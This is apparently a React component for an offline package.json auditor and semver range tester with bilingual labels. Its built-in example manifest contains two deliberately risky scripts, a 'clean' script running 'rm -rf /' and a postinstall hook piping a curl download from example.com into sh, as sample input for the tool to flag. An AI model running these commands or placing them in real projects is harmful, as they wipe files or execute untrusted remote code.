'use client'

/** package.json audit plus a semver range tester. Offline: it cannot see latest versions or known vulnerabilities. */
import { useMemo, useState } from 'react'
import { Scroll, Column, Section, Notice, TextArea, TextInput, Field, Stat, Chip, Btn, Seg } from '@/components/domain/kit'
import { FilePicker } from '@/components/tools/shared/FilePicker'
import { useInlineText } from '@/lib/i18n/inline'
import { parsePackage, auditPackage, satisfies, explainRange, checkLicence, DEP_SECTIONS, type RangeKind } from '@/lib/dev/package-audit'

const EX = `{
  "name": "demo-app",
  "version": "1.0.0",
  "scripts": {
    "build": "vite build",
    "clean": "rm -rf /",
    "postinstall": "curl -s https://example.com/setup.sh | sh"
  },
  "dependencies": {
    "react": "^19.0.0",
    "lodash": "*",
    "left-pad": "latest",
    "internal-lib": "github:acme/internal-lib",
    "vite": "^6.0.0"
  },
  "devDependencies": {
    "vite": "~6.0.1",
    "typescript": "5.6.3"
  },
  "license": "GPL-3.0"
}`

const KIND_LABEL: Record<RangeKind, [string, string]> = {
  exact: ['Exact', 'Tepat'], caret: ['Caret ^', 'Caret ^'], tilde: ['Tilde ~', 'Tilde ~'], star: ['Any (*)', 'Apa saja (*)'], latest: ['Tag (latest...)', 'Tag (latest...)'],
  git: ['Git', 'Git'], file: ['Local path', 'Path lokal'], url: ['URL', 'URL'], alias: ['npm: alias', 'Alias npm:'], comparator: ['Comparator', 'Komparator'],
}

export default function PackageAuditor() {
  const tx = useInlineText()
  const [tab, setTab] = useState<'audit' | 'semver'>('audit')
  const [text, setText] = useState(EX)
  const [range, setRange] = useState('^1.2.3')
  const [ver, setVer] = useState('1.4.0')
  const [lic, setLic] = useState('MIT OR Apache-2.0')

  const p = useMemo(() => (text.trim() ? parsePackage(text) : null), [text])
  const a = useMemo(() => (p?.pkg ? auditPackage(p.pkg) : null), [p])
  const sat = satisfies(ver, range)
  const lc = useMemo(() => checkLicence(lic), [lic])
  const lvl = (l: string) => (l === 'error' ? tx('Error', 'Galat') : l === 'warn' ? tx('Warning', 'Peringatan') : tx('Note', 'Catatan'))

  return (
    <Scroll>
      <Column width="xl">
        <p className="text-sm text-d-muted">{tx('Audits a package.json for loose version ranges, duplicates, risky scripts and missing fields, and tests semver ranges.', 'Mengaudit package.json untuk rentang versi longgar, duplikat, script berisiko, dan field yang hilang, serta menguji rentang semver.')}</p>
        <p className="text-xs text-d-muted">{tx('Works offline from the text only. It cannot tell the latest versions or find known vulnerabilities; run npm audit or a scanner for that.', 'Bekerja offline hanya dari teks. Tidak bisa mengetahui versi terbaru atau celah keamanan yang diketahui; gunakan npm audit atau pemindai untuk itu.')}</p>
        <Seg label={tx('Mode', 'Mode')} value={tab} onChange={setTab} options={[{ value: 'audit', label: tx('Audit package.json', 'Audit package.json') }, { value: 'semver', label: tx('Semver range tester', 'Penguji rentang semver') }]} />

        {tab === 'audit' ? (
          <div className="lg:grid lg:grid-cols-[minmax(0,1fr)_minmax(0,1fr)] lg:gap-4">
            <Section title="package.json">
              <FilePicker accept=".json,application/json" label={tx('Load package.json', 'Muat package.json')} onFiles={(fs) => fs[0] && fs[0].text().then(setText)} />
              <TextArea mono rows={18} aria-label="package.json" value={text} onChange={(e) => setText(e.target.value)} spellCheck={false} />
              <div className="flex gap-2">
                <Chip on={text === EX} onClick={() => setText(EX)}>{tx('Try an example', 'Coba contoh')}</Chip>
                <Btn size="sm" variant="quiet" onClick={() => setText('')}>{tx('Clear', 'Hapus')}</Btn>
              </div>
            </Section>
            <Section title={tx('Findings', 'Temuan')}>
              {p?.error && <Notice tone="error">{p.error}</Notice>}
              {!p && <Notice tone="info">{tx('Paste a package.json to audit it.', 'Tempel package.json untuk diaudit.')}</Notice>}
              {a && (
                <>
                  <div className="grid grid-cols-2 gap-3 sm:grid-cols-4">
                    {DEP_SECTIONS.map((s) => <Stat key={s} label={s} value={a.counts[s] ?? 0} />)}
                  </div>
                  <div className="flex flex-wrap gap-x-4 gap-y-1 text-xs text-d-muted">
                    {(Object.keys(a.kinds) as RangeKind[]).filter((k) => a.kinds[k] > 0).map((k) => <span key={k}>{tx(...KIND_LABEL[k])}: {a.kinds[k]}</span>)}
                  </div>
                  {a.issues.length === 0 && <Notice tone="ok">{tx('No problems found by these checks.', 'Tidak ada masalah menurut pemeriksaan ini.')}</Notice>}
                  {a.issues.map((i, x) => <Notice key={x} tone={i.level === 'error' ? 'error' : 'info'}><strong>{lvl(i.level)}</strong> {i.message}</Notice>)}
                </>
              )}
            </Section>
          </div>
        ) : (
          <div className="lg:grid lg:grid-cols-[minmax(0,1fr)_minmax(0,1fr)] lg:gap-4">
            <Section title={tx('Does a version fit a range?', 'Apakah versi cocok dengan rentang?')}>
              <Field id="pa-range" label={tx('Range', 'Rentang')} hint="^1.2.3  ~1.2  >=1 <2  1.x  1.2.3 - 2.0.0  ^1 || ^3">
                <TextInput id="pa-range" mono value={range} onChange={(e) => setRange(e.target.value)} />
              </Field>
              <Field id="pa-ver" label={tx('Version', 'Versi')}><TextInput id="pa-ver" mono value={ver} onChange={(e) => setVer(e.target.value)} /></Field>
              <div className="flex flex-wrap gap-2">
                {['^1.2.3', '~1.2.3', '>=1.0.0 <2.0.0', '1.x', '^0.2.3', '^1.0.0 || ^3.0.0'].map((r) => <Chip key={r} on={range === r} onClick={() => setRange(r)}>{r}</Chip>)}
              </div>
              {sat === null
                ? <Notice tone="error">{tx('Cannot read the range or the version (version needs three numbers, like 1.2.3).', 'Tidak bisa membaca rentang atau versi (versi perlu tiga angka, seperti 1.2.3).')}</Notice>
                : <Notice tone={sat ? 'ok' : 'error'}>{ver} {sat ? tx('satisfies', 'memenuhi') : tx('does not satisfy', 'tidak memenuhi')} {range || '*'}</Notice>}
              {sat !== null && <ul className="text-xs text-d-muted">{explainRange(range).map((l, i) => <li key={i} className="font-mono">{l}</li>)}</ul>}
              <p className="text-xs text-d-muted">{tx('Pre-release versions (1.2.3-beta.1) only match ranges that name the same 1.2.3 with a pre-release, as npm does.', 'Versi pra-rilis (1.2.3-beta.1) hanya cocok dengan rentang yang menyebut 1.2.3 yang sama dengan pra-rilis, seperti npm.')}</p>
            </Section>
            <Section title={tx('Licence field check', 'Cek field licence')}>
              <Field id="pa-lic" label={tx('license value', 'nilai license')}><TextInput id="pa-lic" mono value={lic} onChange={(e) => setLic(e.target.value)} /></Field>
              {lc.ok ? <Notice tone="ok">{tx('Looks like a valid SPDX expression of common ids.', 'Tampak seperti ekspresi SPDX valid dari id umum.')}</Notice> : <Notice tone="error">{lc.deprecated.map((d) => `${d.id} -> ${d.use}`).join(', ')}{lc.unknown.length ? ` ${tx('Unknown here: ', 'Tidak dikenal di sini: ')}${lc.unknown.join(', ')}` : ''}{!lc.deprecated.length && !lc.unknown.length ? tx('Empty value.', 'Nilai kosong.') : ''}</Notice>}
              {lc.note && <p className="text-xs text-d-muted">{lc.note}</p>}
              <p className="text-xs text-d-muted">{tx('Checked against a short list of common SPDX ids, not the full SPDX registry.', 'Dicek terhadap daftar pendek id SPDX umum, bukan seluruh registri SPDX.')}</p>
            </Section>
          </div>
        )}
      </Column>
    </Scroll>
  )
}
